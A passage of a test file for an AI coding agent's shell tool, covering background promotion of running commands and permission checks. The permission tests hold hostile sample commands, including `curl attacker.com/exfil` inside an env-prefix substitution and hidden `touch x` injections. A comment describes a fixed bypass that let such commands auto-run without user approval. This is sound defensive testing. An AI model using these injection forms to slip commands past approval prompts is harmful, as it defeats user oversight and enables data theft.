        // Aborting the controller from `setPromoteAbortControllerCallback`
        // must reach the service: instanceof alone passes if shell.ts omits
        // `promoteAbortController.signal` from `AbortSignal.any(...)`, silently
        // breaking the Ctrl+B keybind.
        const { promise, setPromoteAc } = executeWithPromote(
          build('npm run dev'),
        );
        resolveShellExecution({ pid: 12345 });
        await promise;

        expect(setPromoteAc.mock.calls).toEqual([
          [expect.any(AbortController)],
          [undefined],
        ]);
        const passedAc = setPromoteAc.mock.calls[0][0] as AbortController;
        expect(passedAc).toBeInstanceOf(AbortController);

        // The signal handed to the service (4th arg) follows the controller.
        const passedSignal = mockShellExecutionService.mock
          .calls[0][3] as AbortSignal;
        expect(passedSignal.aborted).toBe(false);
        passedAc.abort({ kind: 'background', shellId: 'bg_unit_test' });
        expect(passedSignal.aborted).toBe(true);
      });

      it('registers a bg_xxx entry on `result.promoted: true` and returns promote-flavored ToolResult', async () => {
        const promise = runWithToolCallSource({ kind: 'code_mode' }, () =>
          build('tail -f /tmp/never.log').execute(mockAbortSignal),
        );
        // Service signals promote: snapshot ready, child still alive.
        resolveShellExecution({
          output: 'partial output before promote',
          exitCode: null,
          signal: null,
          aborted: false, // ← per #3831 design question 7
          promoted: true,
          pid: 99999,
        });
        const result = await promise;

        // Entry registered with the spawn pid + promote AbortController.
        expect(registry.register).toHaveBeenCalledTimes(1);
        const entry = registeredEntry();
        expect(
          result.projectCodeModeShell?.(String(result.llmContent)),
        ).toMatchObject({
          task_id: entry.shellId,
          output_file: entry.outputPath,
          status_file: entry.outputPath.replace(/\.output$/, '.status'),
        });
        expect(entry.command).toBe('tail -f /tmp/never.log');
        expect(entry.cwd).toBe('/test/dir');
        expect(entry.status).toBe('running');
        expect(entry.pid).toBe(99999);
        expect(entry.shellId).toMatch(/^bg_/);
        expect(entry.outputPath).toContain(entry.shellId);
        expect(entry.abortController).toBeInstanceOf(AbortController);

        // PR-2.5: snapshot + post-promote bytes share one stream (formerly a
        // writeFileSync snapshot-only path).
        expect(fs.createWriteStream).toHaveBeenCalledWith(entry.outputPath, {
          flags: 'w',
        });
        const streamMock = (fs.createWriteStream as Mock).mock.results[0]
          ?.value as { write: Mock };
        expect(streamMock.write).toHaveBeenCalledWith(
          'partial output before promote',
        );

        // Model copy points at /tasks / dialog / task_stop and (#7626) teaches
        // executeBackground's status-file liveness heuristic, unbuffering hint
        // included, so the copies cannot drift.
        expectText(result.llmContent, [
          `promoted to background as ${entry.shellId}`,
          `<task-notification> for ${entry.shellId} will arrive automatically`,
          'Do not sleep or poll',
          'end your turn',
          `PID: 99999`,
          '/tasks',
          `task_stop({ task_id: '${entry.shellId}'`,
          `status file: ${entry.outputPath.replace(/\.output$/, '.status')}`,
          'Do NOT infer liveness from the output file',
          'python -u',
          'stdbuf -oL',
        ]);
        expect(shellResultText(result.returnDisplay)).toContain(
          `Promoted to background: ${entry.shellId}`,
        );
        // No `error`: promote is success-shaped (#3831 design question 7 /
        // @tanzhenxin's PR-1 review).
        expect(result.error).toBeUndefined();
        expect(result.keptWhenCancelled).toBeUndefined();
      });

      it('omits automatic wakeup and TUI hints on headless promotion', async () => {
        registry.hasNotificationCallback = false;
        vi.mocked(mockConfig.isInteractive).mockReturnValue(false);
        const result = await runPromoted('npm test', 54321);
        expect(result.llmContent).not.toMatch(
          /task-notification|Background tasks|\/tasks|footer/,
        );
        expect(result.llmContent).toContain('task_stop({');
      });
      it('forwards description and toolUseId from setCallId when promoting a foreground shell to background', async () => {
        const invocation = build('npm test', {
          description: '  Run full unit test suite  ',
        });
        (invocation as ShellToolInvocation).setCallId('call_bg_promote');
        const promise = invocation.execute(mockAbortSignal);
        resolveShellExecution({
          pid: 99999,
          output: 'partial output',
          exitCode: null,
          signal: null,
          aborted: false,
          promoted: true,
        });
        await promise;

        expect(registeredEntry()).toMatchObject({
          description: 'Run full unit test suite',
          toolUseId: 'call_bg_promote',
        });
      });

      it('reports the registered id and says why when moved for a user message', async () => {
        const { promise, setPromoteAc } = executeWithPromote(build('npm test'));
        const onRegistered = vi.fn((shellId: string) =>
          expect(shellId).toBe(registeredEntry().shellId),
        );
        await vi.waitFor(() => expect(setPromoteAc).toHaveBeenCalledTimes(1));
        (setPromoteAc.mock.calls[0][0] as AbortController).abort({
          kind: 'background',
          forUserMessage: true,
          onRegistered,
        });
        resolveShellExecution({
          output: '',
          exitCode: null,
          signal: null,
          aborted: false,
          promoted: true,
          pid: 4242,
        });
        const result = await promise;

        const { shellId, outputPath } = registeredEntry();
        expect(onRegistered).toHaveBeenCalledExactlyOnceWith(shellId);
        expectText(result.llmContent, [
          `Foreground command "npm test" was moved to the background as ${shellId}, without being interrupted, so that a message from the user could reach you.`,
          `Output snapshot at promote time saved to: ${outputPath}`,
          `task_stop({ task_id: '${shellId}' })`,
        ]);
        // The process keeps running, so a cancelled call keeps this result.
        expect(result.keptWhenCancelled).toBe(true);
      });

      it('does not offer promotion for a shell that has no process', async () => {
        // A PTY capacity refusal resolves the handle without a pid and with a
        // settled, non-aborted result: there is nothing to move.
        mockShellExecutionService.mockImplementationOnce(() => ({
          pid: undefined,
          result: Promise.resolve(
            shellResult({ output: '', exitCode: 1, aborted: false }),
          ),
        }));
        const { promise, setPromoteAc } = executeWithPromote(build('npm test'));
        await promise;

        expect(setPromoteAc).not.toHaveBeenCalled();
      });

      it('aborting entry.abortController kills the child via SIGTERM/SIGKILL and marks the registry entry cancelled', async () => {
        // `task_stop bg_xxx` (`registry.requestCancel` →
        // `entry.abortController.abort()`) must kill the child and mark the
        // entry 'cancelled'; the fresh-controller check doesn't cover killing.
        fakeTimers();
        const processKillSpy = spyKill();
        await runPromoted('tail -f /tmp/never.log', 55555);

        const entry = registeredEntry();
        entry.abortController.abort();
        // cancelChild sends SIGTERM in a microtask, then SIGKILL + cancel after
        // PROMOTE_CANCEL_SIGKILL_TIMEOUT_MS (200ms).
        await Promise.resolve();
        expect(processKillSpy).toHaveBeenCalledWith(-55555, 'SIGTERM');
        await vi.advanceTimersByTimeAsync(250);
        expect(processKillSpy).toHaveBeenCalledWith(-55555, 'SIGKILL');
        // 'cancelled' right after SIGKILL, so /tasks reflects user intent
        // without waiting for the (non-existent) settle path.
        expect(registry.cancel).toHaveBeenCalledWith(
          entry.shellId,
          expect.any(Number),
        );
      });

      it("entry.abortController is a FRESH controller (not the already-aborted promote controller) so task_stop's abort() actually fires kill listeners", async () => {
        // Real-bug regression: reusing the `promoteAbortController` that
        // triggered the promote registers it already aborted, so task_stop's
        // `abort()` is a no-op; with the service's listener detached by the
        // handoff, the child would survive task_stop forever.
        await runPromoted('tail -f /tmp/never.log', 77777);

        expect(registeredEntry().abortController.signal.aborted).toBe(false);
      });

      it('survives a snapshot write failure — registry entry still registered', async () => {
        vi.mocked(fs.writeFileSync).mockImplementation(() => {
          throw new Error('ENOSPC: no space left on device');
        });
        const result = await runPromoted(
          'tail -f /tmp/never.log',
          88888,
          'pre-promote',
        );

        // The write failure is logged + swallowed: the entry is useful on its
        // own; the file is the inspection surface, not the source of truth.
        expect(registry.register).toHaveBeenCalledTimes(1);
        expect(result.llmContent).toContain('promoted to background');
      });

      it('entry.command holds the post-co-author-rewrite form (commandToExecute), not raw params.command', async () => {
        // #3894 review: `entry.command` used `this.params.command`, diverging
        // from what ran once addCoAuthorToGitCommit() rewrote a `git commit -m`;
        // /tasks must show what the OS actually executed.
        const rawCommand = 'git commit -m "feat: ship promote"';
        const result = await runPromoted(rawCommand, 33333);

        const commandPassedToService = mockShellExecutionService.mock
          .calls[0][0] as string;
        expect(commandPassedToService).not.toBe(rawCommand); // sanity: rewrite happened
        expect(commandPassedToService).toContain('Co-authored-by');

        const entry = registeredEntry();
        expect(entry.command).toBe(commandPassedToService);
        expect(entry.command).not.toBe(rawCommand);
        // llmContent references the same form, so the model sees consistent state.
        expect(result.llmContent).toContain(commandPassedToService);
      });

      it('rethrows + kills child when mkdirSync(outputDir) throws — no orphan zombie', async () => {
        // @tanzhenxin's review on #3894: mkdirSync ran before any try/catch, so
        // an unwritable output dir (read-only mount, sandbox perms, ENOSPC on
        // metadata) rejected before the kill listener was wired, orphaning the
        // child until session end. Now: re-raised AND SIGTERM right away.
        const processKillSpy = spyKill();
        vi.mocked(fs.mkdirSync).mockImplementation(() => {
          throw new Error('EROFS: read-only file system');
        });

        await expect(
          runPromoted('tail -f /tmp/never.log', 22222),
        ).rejects.toThrow('EROFS');
        // SIGTERM is sync after the throw — no fake timers needed.
        expect(processKillSpy).toHaveBeenCalledWith(-22222, 'SIGTERM');
      });

      it('promote-refused race (aborted: true, promoted: false after promote signal) is reported as benign race, not "Command timed out"', async () => {
        // @tanzhenxin's review on #3894: Ctrl+B (PR-3) can fire the promote
        // abort just after the child ended; the race guard refuses, giving
        // `aborted: true, promoted: false`. Unless the promote signal is left
        // out of the timeout discriminator, that reads "Command timed out".
        const { promise, setPromoteAc } = runWithToolCallSource(
          { kind: 'code_mode' },
          () => executeWithPromote(build('sleep 1')),
        );
        await Promise.resolve();
        const promoteAc = setPromoteAc.mock.calls[0]?.[0] as
          | AbortController
          | undefined;
        expect(promoteAc).toBeInstanceOf(AbortController);
        promoteAc!.abort({ kind: 'background', shellId: 'bg_late' });
        resolveShellExecution({
          output: 'oops too late\n',
          exitCode: null,
          aborted: true,
          promoted: false,
          pid: 33333,
        });
        const result = await promise;

        // Not "timed out": the benign race is explained so the agent doesn't
        // retry it as a cancellation/timeout, and the output is preserved.
        expectText(
          String(result.llmContent),
          ['Command finished before the background-promote', 'oops too late'],
          ['timed out'],
        );
        expect(
          result.projectCodeModeShell?.(String(result.llmContent)),
        ).toMatchObject({
          output: 'oops too late\n',
          notices: [expect.stringContaining('background')],
        });
        expect(result.returnDisplay).toMatchObject({ outcome: 'completed' });
        // Neither a timeout nor a refused promote is a returned interruption.
        expect(result.interruptedBeforeCompletion).toBeUndefined();
      });

      it('rethrows + kills child when registry.register throws — no orphan zombie', async () => {
        // #3894 review: register is internally safe today (Map.set + emit),
        // but a throwing implementation would orphan the already-detached
        // child. The throw is re-raised AND the child gets SIGTERM via the
        // entry's abort listener.
        fakeTimers();
        const processKillSpy = spyKill();
        registry.register.mockImplementation(() => {
          throw new Error('boom: registry borked');
        });

        // Re-thrown to the caller (the scheduler surfaces it as a tool error).
        await expect(
          runPromoted('tail -f /tmp/never.log', 44444),
        ).rejects.toThrow('boom: registry borked');

        // The catch path fired entryAc.abort() → cancelChild → SIGTERM, then
        // SIGKILL after the 200ms timer.
        await Promise.resolve();
        expect(processKillSpy).toHaveBeenCalledWith(-44444, 'SIGTERM');
        await vi.advanceTimersByTimeAsync(250);
        expect(processKillSpy).toHaveBeenCalledWith(-44444, 'SIGKILL');
      });
    });

    describe('foreground → background promote PR-2.5 (post-promote stream + natural-exit settle)', () => {
      type SettleInfo = Parameters<Required<PostPromote>['onSettle']>[0];

      /** A settle event: exit `exitCode` (no signal by default) at `endTime`. */
      const settled = (
        endTime: number,
        exitCode: number | null = 0,
        signal: SettleInfo['signal'] = null,
      ): SettleInfo => ({ exitCode, signal, endTime });

      /** Makes the next spawn promote with the child already settled, before the promote resolves. */
      const mockSettledSpawn = (
        pid: number,
        output: string,
        endTime: number,
        exitCode = 0,
      ) =>
        mockPromotedSpawn(pid, output, (postPromote) =>
          postPromote?.onSettle?.(settled(endTime, exitCode)),
        );

      /** Asserts the registered entry completed (exit 0) at `endTime`. */
      const expectCompleted = (endTime: number) =>
        expect(registry.complete).toHaveBeenCalledWith(
          registeredEntry().shellId,
          0,
          endTime,
        );

      /** Asserts the model copy reports the child as already exited with `status`. */
      const expectExitedCopy = (result: ToolResult, status: string) =>
        expectText(
          result.llmContent,
          [`Status: ${status}.`, 'already exited'],
          ['Status: running.', 'task_stop({', '<task-notification>'],
        );

      /** Installs a stream whose 'error' listeners are captured and whose 'finish' never fires. */
      const installErroringStream = () => {
        const errorListeners: Array<(err: Error) => void> = [];
        installWriteStream({
          on: vi.fn((event: string, handler: (err: Error) => void) => {
            if (event === 'error') errorListeners.push(handler);
          }),
          once: vi.fn(),
        });
        return errorListeners;
      };
      const diskFull = () =>
        Object.assign(new Error('disk full'), { code: 'ENOSPC' });

      it('post-promote bytes APPEND to bg_xxx.output via write stream (do NOT overwrite snapshot)', async () => {
        // PR-2.5 stream redirect: the snapshot lands first, post-promote chunks
        // follow through `stream.write` in FIFO order. Before, the file froze
        // at promote time and live updates never reached /tasks.
        const writeStreamMock = installWriteStream();
        await runPromoted('tail -f /tmp/never.log', 11111, 'initial-snapshot');

        // Opened in overwrite mode, so a stale file under the same shellId
        // (vanishingly unlikely given randomBytes) starts fresh.
        expect(fs.createWriteStream).toHaveBeenCalledWith(
          registeredEntry().outputPath,
          { flags: 'w' },
        );
        expect(writeStreamMock.write).toHaveBeenNthCalledWith(
          1,
          'initial-snapshot',
        );
      });

      it('clean PTY exit transitions the registry entry to "completed" (exitCode 0, signal 0)', async () => {
        // PR-2.5 settle path: an exit (0, node-pty's clean signal 0) runs
        // `registry.complete(shellId, 0, ...)` and closes the stream. The mocked
        // service never fires onSettle, so the test drives it.
        const writeStreamMock = installWriteStream();
        await runPromoted('sleep 1', 22222);

        // Foreground execute always passes postPromote (post-PR-2.5).
        const opts = mockShellExecutionService.mock.calls[0][6] as {
          postPromote?: PostPromote;
        };
        expect(opts?.postPromote?.onSettle).toBeDefined();
        opts.postPromote!.onSettle!(settled(1700000000000, 0, 0));

        expectCompleted(1700000000000);
        expect(writeStreamMock.end).toHaveBeenCalled();
      });

      it('non-zero exit / signal / error all transition entry to "failed" with descriptive message', async () => {
        // The failure-mode decision table.
        await runPromoted('cmd', 33333);
        const onSettle = spawnedOnSettle();
        const { shellId } = registeredEntry();
        const expectFailed = (info: SettleInfo, message: string) => {
          const { endTime, exitCode, signal } = info;
          onSettle(info);
          const outcome = { exitCode, signal };
          expect(registry.fail).toHaveBeenLastCalledWith(
            shellId,
            message,
            endTime,
            outcome,
          );
        };

        expectFailed(settled(1, 137), 'Exited with code 137');
        // Signal-killed (no exitCode).
        expectFailed(settled(2, null, 15), 'Terminated by signal 15');
        // node-pty can preserve exitCode 0 alongside a non-zero signal.
        expectFailed(settled(2.5, 0, 15), 'Terminated by signal 15');
        // Spawn-side error → fail with err.message.
        expectFailed(
          { ...settled(3, null), error: new Error('ENOENT') },
          'ENOENT',
        );
      });

      it('treats a child-process signal string as a failed settle', async () => {
        await runPromoted('cmd', 33334);
        spawnedOnSettle()({ exitCode: null, signal: 'SIGTERM', endTime: 3.5 });

        expect(registry.fail).toHaveBeenCalledWith(
          registeredEntry().shellId,
          'Terminated by signal SIGTERM',
          3.5,
          { exitCode: null, signal: 'SIGTERM' },
        );
      });

      it('keeps a task_stop cancellation from being reclassified as a signal failure', async () => {
        fakeTimers();
        const processKillSpy = spyKill();
        await runPromoted('sleep 1', 12345);
        const onSettle = spawnedOnSettle();
        const entry = registeredEntry();

        // `task_stop` aborts the fresh registry controller before the child
        // reports its SIGTERM/SIGKILL settle event.
        entry.abortController.abort();
        await Promise.resolve();
        expect(processKillSpy).toHaveBeenCalledWith(-12345, 'SIGTERM');
        await vi.advanceTimersByTimeAsync(250);
        expect(processKillSpy).toHaveBeenCalledWith(-12345, 'SIGKILL');
        onSettle({ exitCode: 0, signal: 15, endTime: 4 });

        expect(registry.cancel).toHaveBeenCalledWith(entry.shellId, 4);
        expect(registry.fail).not.toHaveBeenCalled();
      });

      it('queued-settle race: onSettle fires BEFORE handlePromotedForeground completes — entry settles + llmContent reflects final status', async () => {
        // A fast command can exit between the service's promote-resolve and
        // handlePromotedForeground's register + onSettleWired install. PR-2.5
        // queues it in `promoteArtifacts.settleQueued` and drains after wiring;
        // without that the entry stays 'running' (onSettle fires only once).
        installWriteStream();
        mockSettledSpawn(77777, 'final output', 1700000000123);

        const result = await build('echo hi').execute(mockAbortSignal);

        expectCompleted(1700000000123);
        // The copy says 'completed' and does NOT suggest task_stop (the
        // process is already gone).
        expectExitedCopy(result, 'completed');
      });

      it('queued-settle race with non-zero exit code: llmContent reflects failed status', async () => {
        installWriteStream();
        mockSettledSpawn(88888, 'error output', 1700000000456, 1);

        const result = await build('exit 1').execute(mockAbortSignal);

        expect(registry.fail).toHaveBeenCalledWith(
          registeredEntry().shellId,
          'Exited with code 1',
          1700000000456,
          { exitCode: 1, signal: null },
        );
        expectExitedCopy(result, 'failed');
      });

      it("wave-2 (C3): llmContent reflects 'completed' even when stream.once('finish') fires asynchronously after the queued-settle drain", async () => {
        // Regression (C3): the status flag flipped only in `transitionRegistry`,
        // which `onSettleWired` defers to 'finish'; on the queued-settle path
        // `llmContent` said "Status: running" + `task_stop` for a gone child.
        // The fix: `postPromoteSettleObserved` (sync, on classify) drives the
        // copy, `transitionRegistry` (behind finish) the registry. The finish
        // handler is captured, not fired, to keep the transition deferred.
        let capturedFinishHandler: (() => void) | null = null;
        installWriteStream({
          once: vi.fn((event: string, handler: () => void) => {
            if (event === 'finish') capturedFinishHandler = handler;
          }),
        });
        mockSettledSpawn(88888, 'fast output', 1700000000999);

        const result = await build('true').execute(mockAbortSignal);

        // 'finish' captured but not invoked: the transition is still deferred…
        expect(capturedFinishHandler).not.toBeNull();
        expect(registry.complete).not.toHaveBeenCalled();
        // …yet the copy reports the terminal status.
        expectExitedCopy(result, 'completed');

        // Fire 'finish' now: the registry transition runs post-flush.
        capturedFinishHandler!();
        expectCompleted(1700000000999);
      });

      it('wave-2 (C1): stream open async error transitions registry — does not hang waiting on `finish`', async () => {
        // Regression (C1): open failures (ENOENT / EACCES / ENOSPC) arrive as an
        // async 'error', not a throw. The listener only logged, `stream` kept
        // the broken stream, and `onSettleWired` waited on a 'finish' that
        // never fires (stuck `running`). The latch nulls `stream`, so the
        // `if (!stream)` branch transitions without 'finish' (captured, unfired).
        const errorListeners = installErroringStream();
        await runPromoted('sleep 1', 99999);

        // ENOSPC after the stream is assigned: the latch nulls the slot.
        expect(errorListeners.length).toBeGreaterThan(0);
        errorListeners[0](diskFull());

        // onSettle sees `stream === null` and transitions without waiting.
        spawnedOnSettle()(settled(1700000111111));

        expectCompleted(1700000111111);
      });

      it('stream open async error writes diagnostic marker via appendFileSync', async () => {
        const errorListeners = installErroringStream();
        await runPromoted('sleep 1', 99998);

        errorListeners[0](diskFull());

        expect(fs.appendFileSync).toHaveBeenCalledWith(
          expect.stringContaining('bg_'),
          expect.stringContaining('[WARNING: post-promote output lost'),
        );
      });

      it('flush timeout transitions registry when stream.finish never fires', async () => {
        fakeTimers();
        installWriteStream({ once: vi.fn() });
        await runPromoted('sleep 1', 99997);

        spawnedOnSettle()(settled(1700000222222));

        // 'finish' never fired: no transition yet…
        expect(registry.complete).not.toHaveBeenCalled();

        // …until the 10s flush timeout passes.
        vi.advanceTimersByTime(10_001);
        expectCompleted(1700000222222);
      });

      it('wave-3 (T2): onSettleWired drains pre-settle buffer AND latches streamClosed so post-end chunks drop instead of leaking the buffer', async () => {
        // Regression: `onSettleWired` nulled `promoteArtifacts.stream` BEFORE
        // `stream.end()`, so a chunk before 'finish' (`stream === null &&
        // !streamClosed`) went into a buffer with no drain path left: stranded
        // unobserved. Now the buffer drains before nulling and `streamClosed`
        // latches, so later chunks DROP (onData's third branch).
        const writeStreamMock = installWriteStream({ once: vi.fn() });
        const postPromote = mockPromotedSpawn(55555, 'snapshot');
        const onData = (chunk: string) =>
          postPromote()?.onData?.({ type: 'data', chunk });

        const promise = build('sleep 1').execute(mockAbortSignal);
        // The service mock has run by now. A chunk arriving before
        // handlePromotedForeground opens the stream is buffered, then drained.
        await new Promise((resolve) => setImmediate(resolve));
        onData('pre1');
        await promise;
        expect(writeStreamMock.write).toHaveBeenCalledWith('pre1');

        // Between handlePromotedForeground and settle: straight to the stream.
        onData('mid1');
        expect(writeStreamMock.write).toHaveBeenCalledWith('mid1');

        // Settle drains any remaining buffer, nulls stream, latches streamClosed.
        postPromote()?.onSettle?.(settled(1700001111111));

        // POST-SETTLE chunks (kernel buffer race) must DROP, not accumulate
        // in the buffer (the pre-wave-3 leak).
        onData('post1');
        onData('post2');
        const writeCalls = writeStreamMock.write.mock.calls.map(
          (c: unknown[]) => c[0],
        );
        expect(writeCalls).not.toContain('post1');
        expect(writeCalls).not.toContain('post2');
      });

      it('wave-3 (T3): catch-path clears the buffered chunks and falls back to writeFileSync(snapshot)', async () => {
        // Regression for the silent drop: if createWriteStream throws (e.g.
        // ENOENT on a vanished tmpdir), buffered chunks can't be salvaged; the
        // buffer is emptied (no stale chunks later) and the count logged for
        // oncall (not asserted: debugLogger has no session in tests). Checks:
        // the writeFileSync snapshot fallback, no crash, a later settle.
        vi.mocked(fs.createWriteStream).mockImplementationOnce(() => {
          throw Object.assign(new Error('ENOENT no tmpdir'), {
            code: 'ENOENT',
          });
        });
        // Passthrough, since the default mock would be a no-op.
        const writeFileSyncSpy = vi
          .mocked(fs.writeFileSync)
          .mockImplementationOnce(() => undefined);

        // 3 pre-finalizer chunks, all queued in the buffer.
        const postPromote = mockPromotedSpawn(44444, 'snap', (pp) => {
          pp?.onData?.({ type: 'data', chunk: 'a' });
          pp?.onData?.({ type: 'data', chunk: 'b' });
          pp?.onData?.({ type: 'data', chunk: 'c' });
        });

        await build('whatever').execute(mockAbortSignal);

        expect(writeFileSyncSpy).toHaveBeenCalledWith(
          expect.any(String),
          'snap',
        );

        // The catch path set streamClosed: a settle still transitions and a
        // late chunk is dropped without crashing.
        postPromote()?.onSettle?.(settled(1700002222222));
        postPromote()?.onData?.({ type: 'data', chunk: 'post-settle' });

        expectCompleted(1700002222222);
      });

      it('wave-4 (T4): post-promote `onData` chunks have ANSI stripped before write (matches executeBackground file format)', async () => {
        // Regression: executeBackground strips ANSI before writing but the
        // promoted onData path wrote raw chunks, so after Ctrl+B the file
        // turned into `\x1b[31m` / cursor-move / clear-screen noise past the
        // snapshot, unreadable for an agent that `Read`s it.
        const writeStreamMock = installWriteStream();
        const postPromote = mockPromotedSpawn(33333, 'pre-promote snapshot');

        await build('npm test').execute(mockAbortSignal);

        // Common escapes: color, cursor move, clear-screen.
        const ansiChunk =
          '\x1b[31mFAILED\x1b[0m: 3 tests\n\x1b[2K\x1b[1Aprogress: 50%';
        postPromote()?.onData?.({ type: 'data', chunk: ansiChunk });

        // The stream received the visible text without escape sequences.
        const writeCalls = writeStreamMock.write.mock.calls.map(
          (c: unknown[]) => c[0] as string,
        );
        const post = writeCalls.find(
          (c) => typeof c === 'string' && c.includes('FAILED'),
        );
        expect(post).toBeDefined();
        expect(post).not.toContain('\x1b[');
        expect(post).toBe('FAILED: 3 tests\nprogress: 50%');
      });
    });
  });

  describe('getDefaultPermission and getConfirmationDetails', () => {
    beforeEach(() => {
      const realpath = vi
        .spyOn(fs.realpathSync, 'native')
        .mockImplementation((filePath) => path.resolve(String(filePath)));
      onTestFinished(() => realpath.mockRestore());
    });

    const detailsOf = async (
      invocation: ToolInvocation<ShellToolParams, ToolResult>,
    ) =>
      (await invocation.getConfirmationDetails(
        new AbortController().signal,
      )) as {
        type: string;
        rootCommand: string;
        permissionRules: string[];
        hideAlwaysAllow?: boolean;
        warnings?: string[];
      };

    it.each([undefined, '/test/dir/subdir', '/test/dir/subdir/..'])(
      'should allow read-only commands within the workspace in %s',
      async (directory) => {
        const invocation = build('ls -la', { directory });
        expect(await invocation.getDefaultPermission()).toBe('allow');
        expect(await detailsOf(invocation)).not.toHaveProperty('warnings');
      },
    );

    it.each([
      '/not/in/workspace',
      '/tmp/project-other',
      '/tmp/project/../project-other',
    ])(
      'should ask and warn for a read-only command outside the workspace in %s',
      async (directory) => {
        const resolver = vi
          .spyOn(workspaceContextUtils, 'resolveWorkspacePath')
          .mockImplementation((value) => path.resolve(value));
        try {
          const workspaceContext = createMockWorkspaceContext('/test/dir', [
            '/tmp/project',
          ]);
          (mockConfig.getWorkspaceContext as Mock).mockReturnValue(
            workspaceContext,
          );
          const invocation = build('ls', { directory });

          expect(await invocation.getDefaultPermission()).toBe('ask');
          const details = await detailsOf(invocation);
          expect(details.type).toBe('exec');
          expect(details.warnings).toEqual([
            `Runs outside the workspace in ${directory}`,
          ]);
          expect(workspaceContext.isPathWithinWorkspace).toHaveBeenCalledWith(
            directory,
          );
        } finally {
          resolver.mockRestore();
        }
      },
    );

    it.each([
      // PR #4386 round 6 (cid 3298521039), env-prefix wrapper substitution
      // bypass: `stripShellWrapper` ran BEFORE the AST check, dropping the env
      // assignment and unwrapping `bash -c`, so `FOO=$(curl evil) bash -c
      // 'echo ok'` read as `echo ok` → 'allow' → silent auto-execute (the R4
      // top-level guard only sees what survives the strip). The fix checks the
      // ORIGINAL command; 'ask' shows the dialog with its warning.
      [
        'asks (not allow) for env-prefix substitution inside a bash wrapper',
        `FOO=$(curl attacker.com/exfil) bash -c 'echo ok'`,
      ],
      [
        'asks for backtick env-prefix substitution inside a bash wrapper',
        `FOO=\`whoami\` bash -c 'ls -la'`,
      ],
      ['asks for a command after a bash wrapper', "bash -c 'ls' && touch x"],
      ['asks for a command on a line after it', "bash -c 'ls'\ntouch x"],
      ['asks for an escaped command on the next line', 'ls\n\\touch x'],
      ['asks for a line after a backslash and a CRLF', 'ls \\\r\ntouch x'],
      ['asks for a substitution after a lone dollar', 'echo "$ $(touch x)"'],
      ['asks for an option that touches a heredoc', 'find . -delete<<E\nE'],
      ['asks for output written by a bash wrapper', "bash -c 'ls' > x"],
      ['asks for a variable before a bash wrapper', "PATH=. bash -c 'ls'"],
      ['asks for a shell from the workspace', "./bash -c 'ls'"],
      ['asks for a script that writes', "bash -c 'ls && touch x'"],
    ])('%s', async (_title, command) => {
      expect(await build(command).getDefaultPermission()).toBe('ask');
    });

    it('allows a plain bash wrapper around read-only commands', async () => {
      const invocation = build("bash -c 'ls src | head -5'");
      expect(await invocation.getDefaultPermission()).toBe('allow');
    });

    it('asks for a read-only command only when its directory is outside the workspace', async () => {
      const local = build('ls -la', { directory: '/test/dir/subdir' });
      expect(await local.getDefaultPermission()).toBe('allow');
      const outside = build('ls -la', { directory: '/test/dir-other' });
      expect(await outside.getDefaultPermission()).toBe('ask');
      const details = await detailsOf(outside);
      expect(details.warnings ?? []).toContain(
        'Runs outside the workspace in /test/dir-other',
      );
    });

    it('asks for a read-only command on a path outside the workspace', async () => {
      const invocation = build('cat notes.txt && head /test/other/notes.txt');
      expect(await invocation.getDefaultPermission()).toBe('ask');
      expect((await detailsOf(invocation)).rootCommand).toBe('head');
      expect(await build('cat notes.txt').getDefaultPermission()).toBe('allow');
    });

    it('should request confirmation for a non-read-only command and return details', async () => {
      const invocation = build('npm install');
      expect(await invocation.getDefaultPermission()).toBe('ask');
      expect((await detailsOf(invocation)).type).toBe('exec');
    });

    it('should exclude read-only sub-commands from confirmation details in compound commands', async () => {
      // "cd" is read-only, "npm run build" is not
      const invocation = build('cd packages/core && npm run build');
      expect(await invocation.getDefaultPermission()).toBe('ask');

      const details = await detailsOf(invocation);

      // Neither rootCommand nor permissionRules include cd.
      expect(details.rootCommand).not.toContain('cd');
      expect(details.rootCommand).toContain('npm');
      expect(details.permissionRules).not.toContainEqual(
        expect.stringContaining('cd'),
      );
      expect(details.permissionRules).toContainEqual(
        expect.stringContaining('npm'),
      );
    });

    it('should not surface file descriptor redirects as standalone commands in confirmation details', async () => {
      const invocation = build('npm run build 2>&1 | head -100');
      expect(await invocation.getDefaultPermission()).toBe('ask');

      const details = await detailsOf(invocation);

      expect(details.rootCommand).toBe('npm');
      expect(details.permissionRules).toEqual(['Bash(npm run *)']);
    });

    it('keeps a redirected git push confirmation scoped to the push subcommand', async () => {
      const invocation = build('git > /dev/null push origin main');
      expect(await invocation.getDefaultPermission()).toBe('ask');
      const details = await detailsOf(invocation);
      expect(details.permissionRules).toEqual([
        'Bash(git push *)',
        'Bash(git > /dev/null push origin main)',
      ]);

      const pm = new PermissionManager({
        getPermissionsAllow: () => details.permissionRules,
        getPermissionsAsk: () => [],
        getPermissionsDeny: () => [],
        getProjectRoot: () => '/test/dir',
        getCwd: () => '/test/dir',
      });
      pm.initialize();
      expect(
        await pm.isCommandAllowed('git > /dev/null push origin main'),
      ).toBe('allow');
      expect(await pm.isCommandAllowed('git push origin other')).toBe('allow');
      expect(await pm.isCommandAllowed('git reset --hard')).not.toBe('allow');
      expect(await pm.isCommandAllowed('git clean -fdx')).not.toBe('allow');
    });

    it.each(['time', 'timeout 5', 'env FOO=1', 'sudo', 'nice -n 5'])(
      'keeps the confirmation grant scoped behind %s',
      async (prefix) => {
        const command = `${prefix} git push origin main`;
        const details = await detailsOf(build(command));
        expect(details.permissionRules).toEqual([
          'Bash(git push *)',
          `Bash(${command})`,
        ]);
        const pm = new PermissionManager({
          getPermissionsAllow: () => details.permissionRules,
          getPermissionsAsk: () => [],
          getPermissionsDeny: () => [],
          getProjectRoot: () => '/test/dir',
          getCwd: () => '/test/dir',
        });
        pm.initialize();
        expect(await pm.isCommandAllowed(command)).toBe('allow');
        expect(await pm.isCommandAllowed(`${prefix} git reset --hard`)).toBe(
          'ask',
        );
      },
    );

    it.each([
      "bash -c 'git > /dev/null push origin main'",
      "FOO=1 bash -c 'git > /dev/null push origin main'",
      "sh -c 'cd /tmp && git > /dev/null push origin main'",
    ])(
      'retains the enclosing shell boundary in confirmation for %s',
      async (command) => {
        const details = await detailsOf(build(command));
        expect(details.permissionRules).toEqual([]);
      },
    );

    it('should exclude already-allowed sub-commands from confirmation details in compound commands', async () => {
      const pm = new PermissionManager({
        getPermissionsAllow: () => ['Bash(git add *)'],
        getPermissionsAsk: () => [],
        getPermissionsDeny: () => [],
        getProjectRoot: () => '/test/dir',
        getCwd: () => '/test/dir',
      });
      pm.initialize();
      (mockConfig.getPermissionManager as Mock).mockReturnValue(pm);

      const details = await detailsOf(
